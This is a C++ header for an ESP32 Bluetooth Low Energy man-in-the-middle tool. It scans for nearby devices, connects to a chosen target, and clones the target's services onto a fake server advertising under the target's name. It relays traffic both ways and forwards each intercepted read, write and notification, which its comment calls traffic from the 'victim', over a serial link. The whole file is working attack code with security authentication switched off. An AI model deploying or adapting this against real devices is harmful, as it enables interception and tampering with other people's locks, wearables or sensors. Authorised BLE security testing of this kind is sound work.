#pragma once
#include <NimBLEDevice.h>
#include "protocol.h"
#include "uart_comm.h"

#define MAX_SCAN_RESULTS 20

class BleMitm : public NimBLEClientCallbacks,
                public NimBLEServerCallbacks,
                public NimBLECharacteristicCallbacks {
public:
    struct ScanEntry {
        NimBLEAddress addr;
        int8_t rssi;
        std::string name;
        uint8_t addr_type;
    };

    ScanEntry scan_results[MAX_SCAN_RESULTS];
    int scan_count = 0;
    bool mitm_active = false;
    UartComm* uart = nullptr;

    NimBLEClient* target_client = nullptr;
    NimBLEServer* fake_server = nullptr;

    struct ProxiedChar {
        NimBLERemoteCharacteristic* remote;
        NimBLECharacteristic* local;
        uint16_t handle;
    };
    std::vector<ProxiedChar> proxied_chars;

    void begin(UartComm* u) {
        uart = u;
        NimBLEDevice::init("BLE_MITM_PROXY");
        NimBLEDevice::setPower(ESP_PWR_LVL_P9);
        NimBLEDevice::setSecurityAuth(false, false, false);
    }

    void startScan(uint16_t duration_sec = 10) {
        scan_count = 0;
        NimBLEScan* scan = NimBLEDevice::getScan();
        scan->setActiveScan(true);
        scan->setInterval(100);
        scan->setWindow(99);

        NimBLEScanResults results = scan->start(duration_sec, false);

        for (int i = 0; i < results.getCount() && scan_count < MAX_SCAN_RESULTS; i++) {
            const NimBLEAdvertisedDevice* dev = results.getDevice(i);
            scan_results[scan_count].addr = dev->getAddress();
            scan_results[scan_count].rssi = dev->getRSSI();
            scan_results[scan_count].name = dev->getName();
            scan_results[scan_count].addr_type = dev->getAddressType();
            scan_count++;

            scan_result_t sr = {};
            memcpy(sr.addr, dev->getAddress().getNative(), 6);
            sr.rssi = dev->getRSSI();
            sr.addr_type = dev->getAddressType();
            std::string name = dev->getName();
            sr.name_len = min((int)name.length(), 31);
            memcpy(sr.name, name.c_str(), sr.name_len);
            uart->send(RSP_SCAN_RESULT, (uint8_t*)&sr, sizeof(sr));
        }

        uart->sendSimple(RSP_SCAN_DONE);
    }

    bool startMitm(int target_idx) {
        if (target_idx < 0 || target_idx >= scan_count) {
            uart->sendSimple(RSP_MITM_ERROR);
            return false;
        }

        ScanEntry& target = scan_results[target_idx];

        target_client = NimBLEDevice::createClient();
        target_client->setClientCallbacks(this);

        if (!target_client->connect(target.addr, target.addr_type)) {
            uart->sendSimple(RSP_MITM_ERROR);
            return false;
        }

        fake_server = NimBLEDevice::createServer();
        fake_server->setCallbacks(this);
        proxied_chars.clear();

        auto services = target_client->getServices(true);
        for (auto* rsvc : *services) {
            NimBLEService* lsvc = fake_server->createService(rsvc->getUUID());
            auto chars = rsvc->getCharacteristics(true);
            for (auto* rchar : *chars) {
                uint32_t props = rchar->canRead() ? NIMBLE_PROPERTY::READ : 0;
                props |= rchar->canWrite() ? NIMBLE_PROPERTY::WRITE : 0;
                props |= rchar->canWriteNoResponse() ? NIMBLE_PROPERTY::WRITE_NR : 0;
                props |= rchar->canNotify() ? NIMBLE_PROPERTY::NOTIFY : 0;
                props |= rchar->canIndicate() ? NIMBLE_PROPERTY::INDICATE : 0;

                NimBLECharacteristic* lchar = lsvc->createCharacteristic(
                    rchar->getUUID(), props);
                lchar->setCallbacks(this);

                if (rchar->canRead()) {
                    lchar->setValue(rchar->readValue());
                }

                if (rchar->canNotify() || rchar->canIndicate()) {
                    rchar->subscribe(rchar->canNotify(),
                        [this, lchar](NimBLERemoteCharacteristic* rc,
                                      uint8_t* data, size_t len, bool isNotify) {
                            lchar->setValue(data, len);
                            lchar->notify(isNotify);
                            reportData(1, rc->getHandle(), data, len);
                        });
                }

                ProxiedChar pc = {rchar, lchar, rchar->getHandle()};
                proxied_chars.push_back(pc);
            }
            lsvc->start();
        }

        NimBLEAdvertising* adv = NimBLEDevice::getAdvertising();
        if (!target.name.empty()) {
            adv->setName(target.name);
        }
        adv->start();

        mitm_active = true;
        uart->sendSimple(RSP_MITM_STARTED);
        return true;
    }

    void stopMitm() {
        mitm_active = false;
        NimBLEDevice::getAdvertising()->stop();

        if (target_client && target_client->isConnected()) {
            target_client->disconnect();
        }

        if (fake_server) {
            NimBLEDevice::destroyServer();
            fake_server = nullptr;
        }

        proxied_chars.clear();
        uart->sendSimple(RSP_MITM_STOPPED);
    }

    // NimBLECharacteristicCallbacks - intercept writes from victim
    void onWrite(NimBLECharacteristic* chr, NimBLEConnInfo& connInfo) override {
        for (auto& pc : proxied_chars) {
            if (pc.local == chr && pc.remote) {
                NimBLEAttValue val = chr->getValue();
                pc.remote->writeValue(val.data(), val.size(),
                    !pc.remote->canWriteNoResponse());
                reportData(0, pc.handle, val.data(), val.size());
                break;
            }
        }
    }

    void onRead(NimBLECharacteristic* chr, NimBLEConnInfo& connInfo) override {
        for (auto& pc : proxied_chars) {
            if (pc.local == chr && pc.remote) {
                NimBLEAttValue val = pc.remote->readValue();
                chr->setValue(val.data(), val.size());
                reportData(1, pc.handle, val.data(), val.size());
                break;
            }
        }
    }

    // NimBLEClientCallbacks
    void onDisconnect(NimBLEClient* client, int reason) override {
        if (mitm_active) stopMitm();
    }

    // NimBLEServerCallbacks
    void onDisconnect(NimBLEServer* server, NimBLEConnInfo& connInfo, int reason) override {
        if (mitm_active) {
            NimBLEDevice::getAdvertising()->start();
        }
    }

private:
    void reportData(uint8_t direction, uint16_t handle,
                    const uint8_t* data, size_t len) {
        if (!uart || len > 256) return;
        mitm_data_t pkt = {};
        pkt.direction = direction;
        pkt.handle = handle;
        pkt.data_len = len;
        memcpy(pkt.data, data, len);
        uart->send(RSP_MITM_DATA, (uint8_t*)&pkt,
                   5 + len); // 1+2+2 header + data
    }
};
